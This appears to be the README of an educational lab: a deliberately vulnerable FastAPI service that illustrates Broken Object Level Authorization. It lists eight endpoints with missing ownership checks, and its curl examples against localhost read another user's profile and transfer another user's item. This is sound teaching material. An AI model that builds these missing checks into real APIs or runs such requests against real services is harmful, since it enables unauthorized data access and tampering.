# BOLA Lab Service

An educational lab demonstrating Broken Object Level Authorization (BOLA) vulnerabilities.

## Architecture

Client --> FastAPI (uvicorn)
|
Routers: auth, users, items
|
SQLAlchemy + SQLite

## Vulnerable Endpoints
1. **POST /items/**: Body-based owner_id without checking current user. (ItemCreate)
2. **GET /items/{item_id}**: Path-based ID, missing owner enforcement.
3. **GET /items/by-query?id={id}**: Query param ID, insecure direct reference.
4. **PUT /items/{item_id}**: Update without verifying ownership.
5. **PUT /items/transfer/{item_id}?new_owner={id}**: Transfer without permission check.
6. **GET /users/{id}**: Missing check that id == current_user.id.
7. **PUT /users/{id}**: Update any user without owner check.
8. **DELETE /users/{id}**: Delete any user.

## Fixed Endpoints
- **GET /users/**: Now returns only current user's information (BOLA fixed)

## Running the Lab

```bash
git clone https://github.com/VH808/bola1.git
cd bola1
docker-compose up --build -d
```

## Exploitation Examples

# 1. Login as user1
```bash
token=$(curl -s -X POST "http://localhost:8000/auth/token" -F "username=user1" -F "password=pass" | jq -r .access_token)
```

# 2. Access user2's profile
```bash
curl -H "Authorization: Bearer $token" http://localhost:8000/users/2
```

# 3. Transfer item 1 to user3 (now using PUT method)
```bash
curl -X PUT -H "Authorization: Bearer $token" \
  "http://localhost:8000/items/transfer/1?new_owner=3"
```
